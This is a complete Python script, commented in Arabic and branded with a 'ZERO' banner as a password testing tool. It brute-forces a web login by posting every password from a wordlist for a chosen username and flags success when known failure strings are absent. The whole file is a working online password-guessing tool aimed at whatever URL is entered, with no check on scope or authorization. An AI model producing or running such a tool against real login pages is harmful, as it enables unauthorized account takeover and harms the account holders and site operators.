import requests
import sys
import pyfiglet # لإضافة الخطوط الكبيرة
from termcolor import colored # لإضافة الألوان

# هام: يجب تعديل هذه المفاتيح لتناسب الموقع الذي تختبره
USERNAME_FIELD = 'username'  # مثال: قد يكون 'user' أو 'email'
PASSWORD_FIELD = 'password'  # مثال: قد يكون 'pass' أو 'pwd'


def print_banner():
    """تطبع شعار "ZERO" باستخدام pyfiglet."""
    
    # استخدام pyfiglet لإنشاء نص "ZERO" بخط كبير
    banner_text = pyfiglet.figlet_format("ZERO", font="slant")
    
    # طباعة الشعار باللون الأحمر الفاتح (red)
    print(colored(banner_text, 'red'))
    
    # إضافة سطر ترحيبي ملون
    welcome_text = "⚡ Welcome to the Password Testing Tool ⚡"
    print(colored(welcome_text.center(80), 'yellow', attrs=['bold']))
    print("-" * 80)


def get_user_input():
    """يحصل على المدخلات المطلوبة من المستخدم بشكل تفاعلي ومُلوّن."""

    # طباعة الشعار عند بدء التشغيل
    print_banner()

    # استخدام وظيفة input() مع تنسيق النص
    
    # 1. إدخال الرابط
    url_prompt = colored("1. أدخل رابط واجهة تسجيل الدخول بالكامل (مثال: https://www.test): ", 'cyan', attrs=['bold'])
    url = input(url_prompt)
    
    if not url.startswith('http'):
        print(colored("[-] خطأ: يجب أن يبدأ الرابط بـ http:// أو https://", 'red'))
        sys.exit(1)
        
    # 2. إدخال اسم المستخدم
    user_prompt = colored("2. أدخل اسم المستخدم الذي تريد اختباره عليه: ", 'cyan', attrs=['bold'])
    username = input(user_prompt)

    # 3. إدخال ملف الكلمات
    wordlist_prompt = colored("3. أدخل المسار الكامل لملف كلمات المرور (Wordlist): ", 'cyan', attrs=['bold'])
    wordlist_file = input(wordlist_prompt)

    return url, username, wordlist_file


def brute_force(url, username, wordlist_file):
    """يقوم بتنفيذ محاولات تسجيل الدخول مع إخراج مُلوّن."""

    try:
        with open(wordlist_file, 'r') as f:
            passwords = f.readlines()
    except FileNotFoundError:
        print(colored(f"\n[!] خطأ: لم يتم العثور على ملف قائمة الكلمات: {wordlist_file}", 'red'))
        sys.exit(1)

    print(colored(f"\n[+] بدأ الاختبار على: {url}", 'green'))
    print(colored(f"[+] المستخدم المستهدف: {username}", 'green'))
    print(colored(f"[+] عدد المحاولات المتوقعة: {len(passwords)}", 'green'))
    print("-" * 80)


    # محاولة تسجيل الدخول
    for password_line in passwords:
        password = password_line.strip()
        
        # إنشاء بيانات الطلب POST
        payload = {
            USERNAME_FIELD: username,
            PASSWORD_FIELD: password
        }

        try:
            response = requests.post(url, data=payload)
            
            # 💡 تحليل الاستجابة (يجب تخصيصه)
            # افترضنا "تسجيل الدخول" و "Incorrect" كنصوص خطأ شائعة
            if "فشل تسجيل الدخول" not in response.text and "Incorrect" not in response.text and response.status_code == 200:
                success_message = colored(f"\n[!!!] تم العثور على كلمة المرور! المستخدم: {username} | كلمة المرور: {password}", 'yellow', attrs=['reverse', 'bold'])
                print(success_message)
                return
            
            # إخراج المحاولات الفاشلة
            sys.stdout.write(colored(f"[-] فشل: {username}:{password}", 'red') + "\r")
            sys.stdout.flush()

        except requests.exceptions.RequestException as e:
            print(colored(f"\n[-] خطأ في الاتصال بالخادم: {e}", 'red'))
            break 
            
    print("\n" + "-" * 80)
    print(colored("[+] انتهى الاختبار. لم يتم العثور على كلمة مرور (أو أن تحليل الاستجابة يحتاج تعديل).", 'blue'))
    print("-" * 80)


if __name__ == '__main__':
    url, username, wordlist_file = get_user_input()
    brute_force(url, username, wordlist_file)
